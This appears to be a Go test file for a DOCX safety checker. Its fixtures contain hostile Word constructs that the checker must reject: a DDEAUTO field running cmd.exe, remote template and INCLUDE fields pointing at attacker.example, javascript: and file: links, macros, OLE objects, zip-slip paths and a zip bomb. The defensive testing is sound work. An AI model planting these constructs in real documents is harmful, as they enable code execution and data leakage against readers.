package docx_test

import (
	"archive/zip"
	"bytes"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/synt0x-lab/pentmax/internal/docx"
	"github.com/synt0x-lab/pentmax/internal/render/rendertest"
)

const (
	contentTypes = `<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">` +
		`<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>` +
		`<Default Extension="xml" ContentType="application/xml"/><Default Extension="png" ContentType="image/png"/>` +
		`<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>` +
		`<Override PartName="/word/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.styles+xml"/>` +
		`<Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>%s</Types>`
	packageRels = `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
		`<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`
	documentRels = `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
		`<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>%s</Relationships>`
	document = `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">` +
		`<w:body>%s</w:body></w:document>`
	styles = `<?xml version="1.0" encoding="UTF-8"?><w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>`
	core   = `<?xml version="1.0" encoding="UTF-8"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" ` +
		`xmlns:dcterms="http://purl.org/dc/terms/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">` +
		`<dcterms:created xsi:type="dcterms:W3CDTF">1970-01-01T00:00:00Z</dcterms:created>` +
		`<dcterms:modified xsi:type="dcterms:W3CDTF">1970-01-01T00:00:00Z</dcterms:modified></cp:coreProperties>`
)

// doc describes a test document; the zero value is a minimal valid one.
type doc struct {
	overrides string // extra content type overrides
	rels      string // extra relationships of word/document.xml
	body      string
	extra     map[string]string // extra parts
	drop      []string          // parts to leave out
}

func (d doc) bytes(t *testing.T) []byte {
	t.Helper()
	parts := map[string]string{
		"[Content_Types].xml":          strings.Replace(contentTypes, "%s", d.overrides, 1),
		"_rels/.rels":                  packageRels,
		"word/document.xml":            strings.Replace(document, "%s", d.body, 1),
		"word/_rels/document.xml.rels": strings.Replace(documentRels, "%s", d.rels, 1),
		"word/styles.xml":              styles,
		"docProps/core.xml":            core,
	}
	for k, v := range d.extra {
		parts[k] = v
	}
	for _, k := range d.drop {
		delete(parts, k)
	}
	return zipOf(t, parts)
}

func zipOf(t *testing.T, parts map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for _, name := range sortedKeys(parts) {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.WriteString(w, parts[name])
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func sortedKeys(m map[string]string) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	for i := range out {
		for j := i + 1; j < len(out); j++ {
			if out[j] < out[i] {
				out[i], out[j] = out[j], out[i]
			}
		}
	}
	return out
}

func para(runs string) string { return `<w:p>` + runs + `</w:p>` }

func complexField(instr ...string) string {
	s := `<w:r><w:fldChar w:fldCharType="begin"/></w:r>`
	for _, i := range instr {
		s += `<w:r><w:instrText xml:space="preserve">` + i + `</w:instrText></w:r>`
	}
	return s + `<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>1</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`
}

const (
	relBase    = `http://schemas.openxmlformats.org/officeDocument/2006/relationships/`
	settingsCT = `<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>`
)

func TestCheck(t *testing.T) {
	t.Parallel()
	settings := `<?xml version="1.0" encoding="UTF-8"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" ` +
		`xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:attachedTemplate r:id="rId1"/></w:settings>`
	remoteTemplate := `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
		`<Relationship Id="rId1" Type="` + relBase + `attachedTemplate" Target="https://attacker.example/t.dotm" TargetMode="External"/></Relationships>`
	bomb := strings.Repeat("\x00", 4<<20)

	for name, tc := range map[string]struct {
		d         doc
		reference string // expected problem in Reference mode ("" = passes)
		output    string // expected problem in Output mode ("" = passes)
	}{
		"minimal": {d: doc{body: para(`<w:r><w:t>Hi</w:t></w:r>`)}},
		"allowed fields": {d: doc{body: para(complexField(" PAGE ") + `<w:fldSimple w:instr=" NUMPAGES \* MERGEFORMAT "/>` +
			complexField(" TOC \\o &quot;1-3&quot; "))}},
		"include via complex field": {
			d:         doc{body: para(complexField(" INCLUDE", `TEXT "\\\\attacker\\share\\x.docx" `))},
			reference: "INCLUDETEXT", output: "INCLUDETEXT",
		},
		"include picture field": {
			d:         doc{body: para(`<w:fldSimple w:instr=" INCLUDEPICTURE &quot;https://attacker.example/p.png&quot; \d "/>`)},
			reference: "INCLUDEPICTURE", output: "INCLUDEPICTURE",
		},
		"dde": {d: doc{body: para(complexField(` DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc" `))}, reference: "DDEAUTO", output: "DDEAUTO"},
		"nested field": {
			d: doc{body: para(`<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> IF 1 = 1 </w:instrText></w:r>` +
				complexField(" PAGE ") + `<w:r><w:fldChar w:fldCharType="end"/></w:r>`)},
			reference: "field IF", output: "field IF",
		},
		"alt chunk": {
			d:         doc{body: `<w:altChunk xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" r:id="rId9"/>`},
			reference: "altChunk", output: "altChunk",
		},
		"embedded object": {d: doc{body: para(`<w:r><w:object/></w:r>`)}, reference: "embedded object", output: "embedded object"},
		"macros": {
			d: doc{
				overrides: `<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>`,
				rels:      `<Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>`,
				extra:     map[string]string{"word/vbaProject.bin": "VBA"},
			},
			reference: "macro", output: "macro",
		},
		"macro-enabled main part": {
			d:         doc{overrides: `<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>`},
			reference: "macroEnabled", output: "macroEnabled",
		},
		"ole embedding": {
			d: doc{
				rels:  `<Relationship Id="rId2" Type="` + relBase + `oleObject" Target="embeddings/oleObject1.bin"/>`,
				extra: map[string]string{"word/embeddings/oleObject1.bin": "OLE"}, overrides: `<Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.oleObject"/>`,
			},
			reference: "OLE", output: "OLE",
		},
		"remote template": {
			d: doc{
				overrides: settingsCT,
				rels:      `<Relationship Id="rId3" Type="` + relBase + `settings" Target="settings.xml"/>`,
				extra:     map[string]string{"word/settings.xml": settings, "word/_rels/settings.xml.rels": remoteTemplate},
			},
			reference: "attached template", output: "attached template",
		},
		"external image": {
			d:         doc{rels: `<Relationship Id="rId2" Type="` + relBase + `image" Target="https://tracker.example/p.png" TargetMode="External"/>`},
			reference: "not a hyperlink", output: "not a hyperlink",
		},
		"hyperlink": {
			d: doc{rels: `<Relationship Id="rId2" Type="` + relBase + `hyperlink" Target="https://example.com/a?b=c" TargetMode="External"/>`},
		},
		"javascript hyperlink": {
			d:         doc{rels: `<Relationship Id="rId2" Type="` + relBase + `hyperlink" Target="javascript:alert(1)" TargetMode="External"/>`},
			reference: `scheme "javascript"`, output: `scheme "javascript"`,
		},
		"file hyperlink": {
			d:         doc{rels: `<Relationship Id="rId2" Type="` + relBase + `hyperlink" Target="file://attacker/share/x" TargetMode="External"/>`},
			reference: `scheme "file"`, output: `scheme "file"`,
		},
		"missing target": {
			d:         doc{rels: `<Relationship Id="rId2" Type="` + relBase + `image" Target="media/none.png"/>`},
			reference: "missing part", output: "missing part",
		},
		"no content type": {
			d:         doc{extra: map[string]string{"word/media/x.gif": "GIF89a"}},
			reference: "no content type", output: "no content type",
		},
		"doctype": {
			d:         doc{extra: map[string]string{"word/styles.xml": `<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "aaaa">]><w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>`}},
			reference: "document type declaration", output: "document type declaration",
		},
		"malformed": {d: doc{body: `<w:p>`}, reference: "not well-formed", output: "not well-formed"},
		"no main document": {
			d:         doc{drop: []string{"_rels/.rels"}},
			reference: "no main document", output: "no main document",
		},
		"no styles": {d: doc{drop: []string{"word/styles.xml"}, rels: ""}, reference: "styles.xml", output: "missing part"},
		"zip bomb": {
			d:         doc{extra: map[string]string{"word/media/bomb.png": bomb}},
			reference: "expands", output: "expands",
		},
	} {
		b := tc.d.bytes(t)
		for mode, want := range map[docx.Mode]string{docx.Reference: tc.reference, docx.Output: tc.output} {
			err := docx.Check(b, mode)
			switch {
			case want == "" && err != nil:
				t.Errorf("%s (mode %d): %v", name, mode, err)
			case want != "" && (err == nil || !strings.Contains(err.Error(), want)):
				t.Errorf("%s (mode %d): %v, want a problem with %q", name, mode, err, want)
			}
		}
	}
}

func TestCheckArchive(t *testing.T) {
	t.Parallel()
	if err := docx.Check([]byte("PK not a zip"), docx.Reference); err == nil {
		t.Error("not a ZIP: accepted")
	}
	for name, part := range map[string]string{"traversal": "../evil.xml", "absolute": "/evil.xml", "backslash": `word\evil.xml`} {
		var buf bytes.Buffer
		zw := zip.NewWriter(&buf)
		w, _ := zw.CreateHeader(&zip.FileHeader{Name: part, Method: zip.Store})
		_, _ = io.WriteString(w, "<x/>")
		_ = zw.Close()
		if err := docx.Check(buf.Bytes(), docx.Reference); err == nil || !strings.Contains(err.Error(), "unsafe part name") {
			t.Errorf("%s: %v", name, err)
		}
	}
	// Duplicate names (case-insensitive, as OPC compares them).
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for _, n := range []string{"word/document.xml", "Word/Document.xml"} {
		w, _ := zw.Create(n)
		_, _ = io.WriteString(w, "<x/>")
	}
	_ = zw.Close()
	if err := docx.Check(buf.Bytes(), docx.Reference); err == nil || !strings.Contains(err.Error(), "twice") {
		t.Errorf("duplicate parts: %v", err)
	}
}

func TestSetDates(t *testing.T) {
	t.Parallel()
	b := doc{body: para(`<w:r><w:t>Hi</w:t></w:r>`)}.bytes(t)
	at := time.Date(2026, 11, 26, 9, 30, 15, 999, time.FixedZone("x", 3600))
	got, err := docx.SetDates(b, at)
	if err != nil {
		t.Fatal(err)
	}
	again, _ := docx.SetDates(b, at)
	if !bytes.Equal(got, again) {
		t.Error("SetDates is not deterministic")
	}
	if err := docx.Check(got, docx.Output); err != nil {
		t.Errorf("the dated document fails the check: %v", err)
	}
	parts := read(t, got)
	if c := parts["docProps/core.xml"]; strings.Count(c, "2026-11-26T08:30:15Z") != 2 || strings.Contains(c, "1970") {
		t.Errorf("core.xml = %s", c)
	}
	for name, want := range read(t, b) {
		if name != "docProps/core.xml" && parts[name] != want {
			t.Errorf("%s changed", name)
		}
	}
	if _, err := docx.SetDates(doc{drop: []string{"docProps/core.xml"}}.bytes(t), at); err == nil {
		t.Error("a document without core properties was dated")
	}
}

func TestEndWithParagraph(t *testing.T) {
	t.Parallel()
	const (
		tbl  = `<w:tbl><w:tr><w:tc><w:p><w:r><w:t>1</w:t></w:r></w:p></w:tc></w:tr></w:tbl>`
		p    = `<w:p><w:r><w:t>x</w:t></w:r></w:p>`
		sect = "<w:sectPr><w:pgSz w:w=\"11906\" w:h=\"16838\" /></w:sectPr>"
		// Section properties inside the last paragraph (a section break).
		inner = `<w:p><w:pPr>` + sect + `</w:pPr></w:p>`
	)
	cases := []struct{ name, in, want string }{
		{"table before the body's section properties", p + tbl + "\n    " + sect + "\n  ", p + tbl + "<w:p/>\n    " + sect + "\n  "},
		{"table without section properties", p + tbl + "\n", p + tbl + "<w:p/>\n"},
		{"paragraph before section properties", tbl + p + sect, tbl + p + sect},
		{"paragraph with inner section properties", tbl + inner, tbl + inner},
		{"table after a paragraph with inner section properties", inner + tbl + " ", inner + tbl + "<w:p/> "},
	}
	for _, c := range cases {
		in := `<w:document><w:body>` + c.in + `</w:body></w:document>`
		got, err := docx.EndWithParagraph([]byte(in))
		if err != nil {
			t.Fatalf("%s: %v", c.name, err)
		}
		if want := `<w:document><w:body>` + c.want + `</w:body></w:document>`; string(got) != want {
			t.Errorf("%s:\n got %s\nwant %s", c.name, got, want)
		}
	}
	empty := []byte(`<w:document><w:body/></w:document>`)
	if got, err := docx.EndWithParagraph(empty); err != nil || !bytes.Equal(got, empty) {
		t.Errorf("an empty body: %s, %v", got, err)
	}
	if _, err := docx.EndWithParagraph([]byte(`<w:document/>`)); err == nil {
		t.Error("a document without a body was accepted")
	}
}

func TestFinish(t *testing.T) {
	t.Parallel()
	tbl := `<w:tbl><w:tblGrid><w:gridCol/></w:tblGrid><w:tr><w:tc><w:p/></w:tc></w:tr></w:tbl>`
	b := doc{body: para(`<w:r><w:t>Hi</w:t></w:r>`) + tbl}.bytes(t)
	at := time.Date(2026, 12, 19, 12, 0, 0, 0, time.UTC)
	got, err := docx.Finish(b, at)
	if err != nil {
		t.Fatal(err)
	}
	if again, _ := docx.Finish(b, at); !bytes.Equal(got, again) {
		t.Error("Finish is not deterministic")
	}
	if twice, _ := docx.Finish(got, at); read(t, twice)["word/document.xml"] != read(t, got)["word/document.xml"] {
		t.Error("a second Finish changed the document again")
	}
	if err := docx.Check(got, docx.Output); err != nil {
		t.Errorf("the finished document fails the check: %v", err)
	}
	parts := read(t, got)
	if !strings.Contains(parts["word/document.xml"], "</w:tbl><w:p/></w:body>") {
		t.Errorf("document.xml = %s", parts["word/document.xml"])
	}
	if c := parts["docProps/core.xml"]; strings.Count(c, "2026-12-19T12:00:00Z") != 2 {
		t.Errorf("core.xml = %s", c)
	}
	for name, want := range read(t, b) {
		if name != "docProps/core.xml" && name != "word/document.xml" && parts[name] != want {
			t.Errorf("%s changed", name)
		}
	}
	if _, err := docx.Finish(doc{drop: []string{"docProps/core.xml"}}.bytes(t), at); err == nil {
		t.Error("a document without core properties was finished")
	}
}

func read(t *testing.T, b []byte) map[string]string {
	t.Helper()
	zr, err := zip.NewReader(bytes.NewReader(b), int64(len(b)))
	if err != nil {
		t.Fatal(err)
	}
	out := map[string]string{}
	for _, f := range zr.File {
		r, _ := f.Open()
		c, _ := io.ReadAll(r)
		_ = r.Close()
		out[f.Name] = string(c)
	}
	return out
}

// TestPandocDocumentsPass checks what Pandoc really writes: its default
// reference document passes as a reference, and a document with a link,
// an image, a table and lists passes as output.
func TestPandocDocumentsPass(t *testing.T) {
	t.Parallel()
	pandoc := rendertest.Pandoc(t)
	env := []string{"SystemRoot=" + os.Getenv("SystemRoot")}
	cmd := exec.Command(pandoc, "--print-default-data-file", "reference.docx") //nolint:gosec,noctx // G204: the pinned test binary
	cmd.Env = env
	ref, err := cmd.Output()
	if err != nil {
		t.Fatal(err)
	}
	if err := docx.Check(ref, docx.Reference); err != nil {
		t.Errorf("Pandoc's reference document: %v", err)
	}
	dir := t.TempDir()
	in := filepath.Join(dir, "in.md")
	md := "# Title\n\nText with a [link](https://example.com/) and `code`.\n\n" +
		"![pixel](data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==)\n\n" +
		"| a | b |\n|---|---|\n| 1 | 2 |\n\n1. one\n2. two\n\n- x\n- y\n\n> quote\n\n```\ncode block\n```\n"
	if err := os.WriteFile(in, []byte(md), 0o600); err != nil {
		t.Fatal(err)
	}
	out := filepath.Join(dir, "out.docx")
	cmd = exec.Command(pandoc, "--sandbox", "--from", "markdown", "--to", "docx", "--output", out, in) //nolint:gosec,noctx // G204: as above
	cmd.Env = env
	if msg, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("pandoc: %v: %s", err, msg)
	}
	b, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	if err := docx.Check(b, docx.Output); err != nil {
		t.Errorf("Pandoc's output: %v", err)
	}
	if _, err := docx.SetDates(b, time.Unix(1700000000, 0)); err != nil {
		t.Errorf("SetDates on Pandoc's output: %v", err)
	}
}
